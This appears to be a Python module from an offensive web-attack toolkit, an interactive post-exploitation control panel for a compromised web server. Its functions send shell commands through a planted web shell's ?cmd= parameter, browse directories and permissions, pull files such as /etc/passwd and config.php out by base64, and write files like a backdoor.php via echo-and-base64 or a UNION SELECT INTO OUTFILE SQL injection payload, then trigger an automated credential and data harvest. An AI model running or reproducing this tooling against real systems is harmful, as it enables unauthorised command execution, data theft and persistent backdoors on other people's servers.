"""
Post-Access Interactive Control Panel
======================================
After confirmed access, provides:
  1. Continue automated attack chain (full harvest + chaining)
  2. Manual exploration mode:
     a. Browse directories (list path, show permissions, size)
     b. Open web terminal (command execution via RCE / SQLi shell)
     c. Download file by path
     d. Modify/write file (via LFI write / SQLi OUTFILE / RCE)
     e. Load saved access point (switch entry points)
     f. Exit to main menu
"""
from __future__ import annotations

import base64
import json
import os
import sys
import time

from Design.colors_cli import console, escape
from Design.menus import render_menu

from modules.attack_config import AttackConfig
from modules.attacks.post_exploit import (
    harvest_all, load_access_points, save_access_point,
)
from modules.attacks.web_exploits import _req
from modules.downloads import save_bytes, save_text
from modules.target import TargetInfo


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def _ask(prompt: str) -> str:
    try:
        return input(f"  [>] {prompt}: ").strip()
    except (EOFError, KeyboardInterrupt):
        return ""


def _build_auth_headers(ap: dict) -> dict:
    headers: dict[str, str] = {"User-Agent": "Mozilla/5.0"}
    evidence = ap.get("evidence", ap)
    token = evidence.get("token")
    cookie = evidence.get("cookie")
    bypass_hdrs = evidence.get("bypass_headers", {})
    if token:
        headers["Authorization"] = f"Bearer {token}"
        headers["Cookie"] = f"session={token}; token={token}; auth={token}"
    if cookie:
        headers["Cookie"] = cookie
    headers.update(bypass_hdrs)
    return headers


def _send_cmd(target: TargetInfo, config: AttackConfig,
              shell_path: str, cmd: str, headers: dict) -> str:
    """Send a command via web shell (?cmd=CMD) and return output."""
    resp = _req(
        target.host, target.port, config.http_use_tls,
        shell_path, params={"cmd": cmd},
        headers=headers,
    )
    if not resp:
        return "(no response)"
    return (resp.get("body") or b"").decode("utf-8", "replace").strip()


# ---------------------------------------------------------------------------
# Sub-menus
# ---------------------------------------------------------------------------

def _browse_directories(target: TargetInfo, config: AttackConfig,
                        ap: dict, shell_path: str) -> None:
    """Interactive directory browser + permission inspector using ?cmd=ls -la <path>."""
    headers = _build_auth_headers(ap)
    current = "/"
    console.print("\n  [primary]Directory Browser & Permission Inspector[/primary]  (type 'exit' to return)\n")
    while True:
        cmd = (
            f"ls -la {current} 2>&1 && echo '--- PERMISSIONS ---' && "
            f"stat -c '%A (%a) owner=%U:%G %n' {current} 2>/dev/null; "
            f"[ -r {current} ] && echo 'READABLE: yes' || echo 'READABLE: no'; "
            f"[ -w {current} ] && echo 'WRITABLE: yes' || echo 'WRITABLE: no'; "
            f"[ -x {current} ] && echo 'EXEC/TRAVERSE: yes' || echo 'EXEC/TRAVERSE: no'"
        )
        output = _send_cmd(target, config, shell_path, cmd, headers)
        if "(no response)" in output:
            # Fallback: try GET request to path
            resp = _req(
                target.host, target.port, config.http_use_tls,
                current, headers=headers, follow_redirects=True,
            )
            output = (resp.get("body") or b"").decode("utf-8", "replace") if resp else "(no response)"
        console.print(f"\n  [bold]  {escape(current)}[/bold]\n")
        console.print(escape(output[:2500]))
        new_path = _ask("cd <path> or 'ls <path>' or 'perm <file>' or 'exit'")
        if new_path.lower() in ("exit", "back", ""):
            break
        if new_path.startswith("perm "):
            fpath = new_path[5:].strip()
            p_out = _send_cmd(
                target, config, shell_path,
                f"ls -ld {fpath} 2>&1; stat -c '%A (%a) %U:%G %s bytes %n' {fpath} 2>/dev/null",
                headers,
            )
            console.print(f"\n  [cyan]{escape(p_out)}[/cyan]\n")
        elif new_path.startswith("ls "):
            current = new_path[3:].strip() or current
        elif new_path.startswith("cd "):
            current = new_path[3:].strip() or current
        elif new_path.startswith("/") or new_path.startswith(".."):
            current = new_path
        else:
            current = os.path.join(current, new_path)


def _web_terminal(target: TargetInfo, config: AttackConfig,
                  ap: dict, shell_path: str) -> None:
    """Interactive web terminal via RCE shell."""
    headers = _build_auth_headers(ap)
    console.print(
        f"\n  [primary]Web Terminal[/primary]  "
        f"shell={escape(shell_path)}  (type 'exit' to return)\n"
        f"  [dim]Commands are sent as: ?cmd=<your_command>[/dim]\n"
    )
    while True:
        try:
            cmd = input("  $ ").strip()
        except (EOFError, KeyboardInterrupt):
            break
        if cmd.lower() in ("exit", "quit", "back"):
            break
        if not cmd:
            continue
        output = _send_cmd(target, config, shell_path, cmd, headers)
        console.print(escape(output))
        # Save command + output
        save_text(
            f"$ {cmd}\n{output}\n",
            "terminal_history.txt", host=target.host, subdir="web",
        )


def _download_file(target: TargetInfo, config: AttackConfig,
                   ap: dict, shell_path: str) -> None:
    """Download a remote file by path."""
    headers = _build_auth_headers(ap)
    file_path = _ask("Remote file path (e.g. /etc/passwd or /var/www/html/config.php)")
    if not file_path:
        return

    # Method 1: direct GET request
    resp = _req(
        target.host, target.port, config.http_use_tls,
        file_path, headers=headers, follow_redirects=True,
    )
    body = b""
    if resp and resp["status"] == 200:
        body = resp.get("body") or b""

    # Method 2: via RCE shell (base64 encode remote file)
    if not body and shell_path:
        cmd = f"base64 {file_path} 2>/dev/null"
        b64_out = _send_cmd(target, config, shell_path, cmd, headers)
        try:
            body = base64.b64decode(b64_out.strip())
        except Exception:
            pass

    if body:
        fname = os.path.basename(file_path) or "downloaded_file"
        saved = save_bytes(body, fname, host=target.host, subdir="extracted")
        console.print(f"  [success]✓ Saved:[/success] [text]{saved}[/text]  ({len(body):,} bytes)")
    else:
        console.print(f"  [warning]  Could not retrieve {escape(file_path)}[/warning]")


def _modify_file(target: TargetInfo, config: AttackConfig,
                 ap: dict, shell_path: str) -> None:
    """Write/modify a remote file via RCE echo or SQLi OUTFILE."""
    headers = _build_auth_headers(ap)
    file_path = _ask("Remote file path to write (e.g. /var/www/html/backdoor.php)")
    if not file_path:
        return
    console.print("  Enter file content (end with a line containing only '---END---'):")
    lines: list[str] = []
    while True:
        try:
            line = input()
        except (EOFError, KeyboardInterrupt):
            break
        if line.strip() == "---END---":
            break
        lines.append(line)
    content = "\n".join(lines)

    # Method 1: via RCE shell using echo + base64
    if shell_path:
        b64_content = base64.b64encode(content.encode()).decode()
        cmd = f"echo {b64_content} | base64 -d > {file_path} 2>&1"
        output = _send_cmd(target, config, shell_path, cmd, headers)
        # Verify
        verify = _send_cmd(target, config, shell_path, f"ls -la {file_path}", headers)
        if file_path.split("/")[-1] in verify:
            console.print(f"  [success]✓ File written:[/success] {escape(file_path)}")
            return
        console.print(f"  [dim]Shell write output: {escape(output[:100])}[/dim]")

    # Method 2: SQLi OUTFILE
    method = ap.get("method", "")
    if "sqli" in method:
        path_param = ap.get("evidence", {}).get("parameter", "id")
        base_path = config.http_path or "/"
        payload = (
            f"1 UNION SELECT '{content.replace(chr(39), chr(39)*2)}',"
            f"NULL,NULL INTO OUTFILE '{file_path}'-- -"
        )
        resp = _req(
            target.host, target.port, config.http_use_tls,
            base_path, params={path_param: payload}, headers=headers,
        )
        if resp and resp["status"] == 200:
            console.print(f"  [success]✓ SQLi OUTFILE write attempted:[/success] {escape(file_path)}")
        else:
            console.print(f"  [warning]  Write via SQLi OUTFILE may have failed[/warning]")
    else:
        console.print(f"  [warning]  No write method available (need RCE shell or SQLi)[/warning]")


# ---------------------------------------------------------------------------
# Main menu
# ---------------------------------------------------------------------------

def _manual_control_menu(
    target: TargetInfo,
    config: AttackConfig,
    ap: dict,
    shell_path: str,
) -> None:
    """Dedicated Manual Exploration Menu after choosing Manual Mode."""
    while True:
        try:
            m_choice = render_menu(
                "MANUAL POST-ACCESS MODE",
                [
                    "Browse directories & check permissions",
                    "Open direct terminal (RCE / shell)",
                    "Download file",
                    "Modify / write file",
                    "Exit manual mode",
                ],
                allow_back=True,
            )
        except Exception:
            break

        if m_choice == 0:
            _browse_directories(target, config, ap, shell_path)
        elif m_choice == 1:
            _web_terminal(target, config, ap, shell_path)
        elif m_choice == 2:
            _download_file(target, config, ap, shell_path)
        elif m_choice == 3:
            _modify_file(target, config, ap, shell_path)
        else:
            break


def run_post_access_menu(
    target: TargetInfo,
    config: AttackConfig,
    access_points: list[dict] | None = None,
) -> None:
    """
    Interactive post-access control panel.
    access_points: list of dicts from access_points.json (or auto-loaded if None).
    """
    if access_points is None:
        access_points = load_access_points(target.host)

    if not access_points:
        console.print(
            "\n  [warning]No saved access points for this host.[/warning]\n"
            "  Run attacks first to establish access.\n"
        )
        return

    # Active access point (default: first / most recent)
    current_ap_idx = len(access_points) - 1
    ap = access_points[current_ap_idx]

    # Determine best shell path from access point extras
    shell_path = (
        ap.get("evidence", {}).get("shell_path")
        or ap.get("evidence", {}).get("shell_url", "").split("?")[0]
        or "/shell.php"
    )

    while True:
        ap = access_points[current_ap_idx]
        method = ap.get("method", "unknown")

        console.print(f"""
[bold primary]╔══════════════════════════════════════════════════════╗
║           POST-ACCESS CONTROL PANEL                 ║
╠══════════════════════════════════════════════════════╣
║  Target : {escape(f"{target.host}:{target.port}"):<40}  ║
║  Method : [cyan]{escape(method):<40}[/cyan]  ║
║  Saved  : {len(access_points)} access point(s)                           ║
╚══════════════════════════════════════════════════════╝[/bold primary]
""")

        try:
            choice = render_menu(
                "POST-ACCESS ACTION",
                [
                    "★ Continue automated attack chain (full harvest + chaining)",
                    "Manual control mode (directories, permissions, terminal, download, modify)",
                    f"Switch saved access point ({current_ap_idx + 1}/{len(access_points)})",
                    "Exit",
                ],
                allow_back=True,
            )
        except Exception:
            break

        if choice == 0:
            # Automated: full harvest + attack chain
            console.print("\n  [bold]Launching automated attack chain + harvest...[/bold]\n")
            harvest_summary = harvest_all(target, config, ap)
            console.print(
                f"\n  [success]Harvest complete:[/success] "
                f"{harvest_summary.get('saved_files', 0)} files, "
                f"{harvest_summary.get('total_bytes', 0):,} bytes\n"
            )
            # Trigger attack chain on current access type
            try:
                from modules.attacks.attack_chain import run_attack_chain
                from modules.finding import FindingResult, VerificationStatus, Severity
                seed = FindingResult(
                    vuln_name=f"Established Access — {method}",
                    endpoint=f"http://{target.host}:{target.port}",
                    technique=method,
                    severity=Severity.CRITICAL,
                    verification_status=VerificationStatus.VERIFIED,
                )
                seed.set_confidence(0.95)
                seed.extras = ap.get("evidence", {})
                chain_results = run_attack_chain(target, config, seed)
                console.print(
                    f"\n  [success]Chain complete:[/success] "
                    f"{len(chain_results)} additional finding(s)\n"
                )
            except Exception as e:
                console.print(f"  [warning]Chain error: {escape(str(e))}[/warning]")

        elif choice == 1:
            _manual_control_menu(target, config, ap, shell_path)

        elif choice == 2:
            # Switch access point
            if len(access_points) == 1:
                console.print("  [dim]Only one access point available.[/dim]")
            else:
                console.print("\n  Available access points:")
                for i, a in enumerate(access_points):
                    marker = "→" if i == current_ap_idx else " "
                    console.print(
                        f"  {marker} [{i + 1}] {a.get('method')} "
                        f"@ {a.get('timestamp', '?')[:19]}"
                    )
                try:
                    sel = input("  Select [1-{}]: ".format(len(access_points))).strip()
                    idx = int(sel) - 1
                    if 0 <= idx < len(access_points):
                        current_ap_idx = idx
                        ap = access_points[idx]
                        shell_path = (
                            ap.get("evidence", {}).get("shell_path")
                            or ap.get("evidence", {}).get("shell_url", "").split("?")[0]
                            or "/shell.php"
                        )
                        console.print(f"  [success]Switched to access point {idx + 1}[/success]")
                except (ValueError, KeyboardInterrupt):
                    pass

        else:
            console.print("\n  [dim]Returning to main menu.[/dim]\n")
            break
